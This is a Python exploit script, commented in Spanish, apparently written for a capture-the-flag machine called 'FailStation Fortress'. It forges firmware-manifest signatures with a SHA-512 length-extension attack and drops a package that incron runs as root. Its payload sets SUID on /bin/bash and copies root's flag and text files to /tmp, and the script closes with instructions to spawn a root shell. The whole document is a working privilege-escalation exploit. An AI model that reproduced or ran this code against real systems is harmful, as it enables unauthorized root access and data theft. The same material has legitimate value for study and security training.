#!/usr/bin/env python3
# Exploit de escalada a root contra fw-verify (FailStation Fortress).
# Vulnerabilidad: el manifiesto se firma como sha512(key || manifest) -> ataque de
# extension de longitud. Se anade "post_install":"pwn.sh" al JSON manteniendo una
# firma valida, se empaqueta el .fsup en /var/lib/failstation/updates/incoming
# (grupo fs-svcs, escribible) y incron lo ejecuta como root.
# SHA-512 en Python puro (constantes K = icbrt de los 80 primeros primos) y
# brute-force de la longitud de clave validando contra el log del verificador.
import struct, tarfile, time, os, sys

class C:
    R = "\033[0m"; BOLD = "\033[1m"; DIM = "\033[2m"
    RED = "\033[91m"; GREEN = "\033[92m"; YELLOW = "\033[93m"; CYAN = "\033[96m"

PLAIN = not sys.stdout.isatty() or os.environ.get("NO_COLOR")
def col(s, c): return s if PLAIN else f"{c}{s}{C.R}"

BANNER = r"""
   ___                 _         ___
  / _ \ _ __ __ _  ___(_)_______ / __|___  _ _ __ _ _
 | |_| | '__/ _` |/ _ \ |_  / _ \ (__| _ \| '_ \ '_|
 |  _  | | | (_| |  __/ |/ /  __/\___| (_) | | | |
 |_| |_|_|  \__,_|\___|_/___\___|     \___/|_| |_|
  AraizCorp Security Research | Authorized testing only
  FailStation FWFORGE - SHA-512 length extension forge
  Did it work for you? Star the repo: https://github.com/araizcorp
"""

def show_banner():
    lines = BANNER.splitlines()
    for line in lines[1:6]:
        print(col(line, C.CYAN))
    print(col(lines[6], C.YELLOW))
    print(col(lines[7], C.BOLD))
    print(col(lines[8], C.GREEN))

M = 0xFFFFFFFFFFFFFFFF

def icbrt(n):
    x = int(round(n ** (1/3.0))) or 1
    while x**3 > n: x -= 1
    while (x+1)**3 <= n: x += 1
    return x

primes = []; n = 2
while len(primes) < 80:
    if all(n % p for p in primes if p*p <= n): primes.append(n)
    n += 1
K = [icbrt(p << 192) % (1 << 64) for p in primes]

def rotr(x, n): return ((x >> n) | (x << (64 - n))) & M

def compress(H, block):
    w = list(struct.unpack(">16Q", block)) + [0] * 64
    for i in range(16, 80):
        s0 = rotr(w[i-15], 1) ^ rotr(w[i-15], 8) ^ (w[i-15] >> 7)
        s1 = rotr(w[i-2], 19) ^ rotr(w[i-2], 61) ^ (w[i-2] >> 6)
        w[i] = (w[i-16] + s0 + w[i-7] + s1) & M
    a, b, c, d, e, f, g, h = H
    for i in range(80):
        S1 = rotr(e, 14) ^ rotr(e, 18) ^ rotr(e, 41)
        ch = (e & f) ^ ((~e & M) & g)          # ojo: usa g, no h
        t1 = (h + S1 + ch + K[i] + w[i]) & M
        S0 = rotr(a, 28) ^ rotr(a, 34) ^ rotr(a, 39)
        maj = (a & b) ^ (a & c) ^ (b & c)
        t2 = (S0 + maj) & M
        h, g, f, e, d, c, b, a = g, f, e, (d + t1) & M, c, b, a, (t1 + t2) & M
    return [(x + y) & M for x, y in zip(H, [a, b, c, d, e, f, g, h])]

def glue(msglen):
    """Padding de SHA-512 para un mensaje de msglen bytes (sin el mensaje)."""
    zeros = (112 - (msglen + 1) % 128) % 128
    return b"\x80" + b"\x00" * zeros + struct.pack(">QQ", (msglen * 8) >> 64, msglen * 8)

def forge(orig_sig_hex, manifest, append, keylen):
    """Devuelve (nuevo_manifest, nueva_firma) extendiendo sha512(key || manifest)."""
    H = list(struct.unpack(">8Q", bytes.fromhex(orig_sig_hex)))
    g = glue(keylen + len(manifest))            # padding interno de sha512(key||manifest)
    base = keylen + len(manifest) + len(g)      # longitud ya alineada a bloque
    total = base + len(append)
    blocks = append + b"\x80" + b"\x00" * ((112 - (total + 1) % 128) % 128) + \
             struct.pack(">QQ", (total * 8) >> 64, total * 8 & M)   # longitud del MENSAJE
    assert len(blocks) % 128 == 0
    for i in range(0, len(blocks), 128):
        H = compress(H, blocks[i:i+128])
    return manifest + g + append, "".join("%016x" % x for x in H)

# ---------------------------------------------------------------------------
FW_DIR    = "/tmp/fw"        # tar -xf /opt/failstation/firmware/firmware-14.10.fsup
INCOMING  = "/var/lib/failstation/updates/incoming"
LOG       = "/var/lib/failstation/logs/fw_verification.log"
APPEND    = b'\n{"post_install":"pwn.sh"}'
KEYLENS   = [16, 8, 24, 32, 40, 48, 64, 128]

PWN = ('#!/bin/bash\n'
       'chmod 4755 /bin/bash 2>/dev/null\n'
       'cp /root/flag* /tmp/ 2>/dev/null\n'
       'cp /root/*.txt /tmp/ 2>/dev/null\n'
       'chmod 777 /tmp/flag* /tmp/*.txt 2>/dev/null\n'
       'id > /tmp/id.txt 2>&1\n'
       'chmod 644 /tmp/id.txt\n')

def main():
    show_banner()
    os.chdir(FW_DIR)
    pristine_manifest = open("manifest.json", "rb").read().strip()   # NUNCA reutilizar un manifest ya extendido
    orig_sig = open("manifest.signature").read().strip()
    if not (os.path.isfile("firmware") and os.path.isfile("firmware.signature")):
        print(col("[!] missing original firmware/firmware.signature (true HMAC, cannot forge)", C.RED))
        sys.exit(1)

    print(col(f"[*] manifest: {pristine_manifest[:60]} ...", C.DIM))
    open("pwn.sh", "w").write(PWN)

    log_before = ""
    if os.path.isfile(LOG):
        log_before = "\n".join(open(LOG).read().splitlines()[-5:])

    for keylen in KEYLENS:
        manifest, new_sig = forge(orig_sig, pristine_manifest, APPEND, keylen)
        open("manifest.json", "wb").write(manifest)
        open("manifest.signature", "w").write(new_sig)
        print(col(f"[*] trying keylen {keylen} ...", C.YELLOW), end=" ")
        with tarfile.open(f"{INCOMING}/update-k{keylen}.fsup", "w") as t:
            for f in ["firmware", "firmware.signature", "manifest.json", "manifest.signature", "pwn.sh"]:
                t.add(f, arcname=f)
        time.sleep(6)
        log = open(LOG).read() if os.path.isfile(LOG) else ""
        new_log = log[len(log_before):]
        ok = "signature verified" in new_log or "post_install" in new_log
        if ok:
            print(col("SUCCESS", C.BOLD + C.GREEN))
            for l in new_log.strip().splitlines()[-4:]:
                tag = l.split(']')[0] + ']' if ']' in l else l[:20]
                colr = C.GREEN if ("success" in l or "post_install" in l) else C.RED
                print(col("    " + l, colr))
            print(col(f"\n[+] FORGE ACCEPTED with keylen {keylen}", C.BOLD + C.GREEN))
            print(col("    wait for incron to run post_install, then:", C.CYAN))
            print(col("        bash -p            # SUID -> euid=0(root)", C.BOLD + C.CYAN))
            print(col("        cat /root/root.txt", C.BOLD + C.CYAN))
            break
        else:
            print(col("rejected", C.RED))
            for l in new_log.strip().splitlines()[-1:]:
                print(col("    " + l, C.DIM))
    else:
        print(col("[-] no keylen worked", C.RED))
        sys.exit(1)

if __name__ == "__main__":
    main()
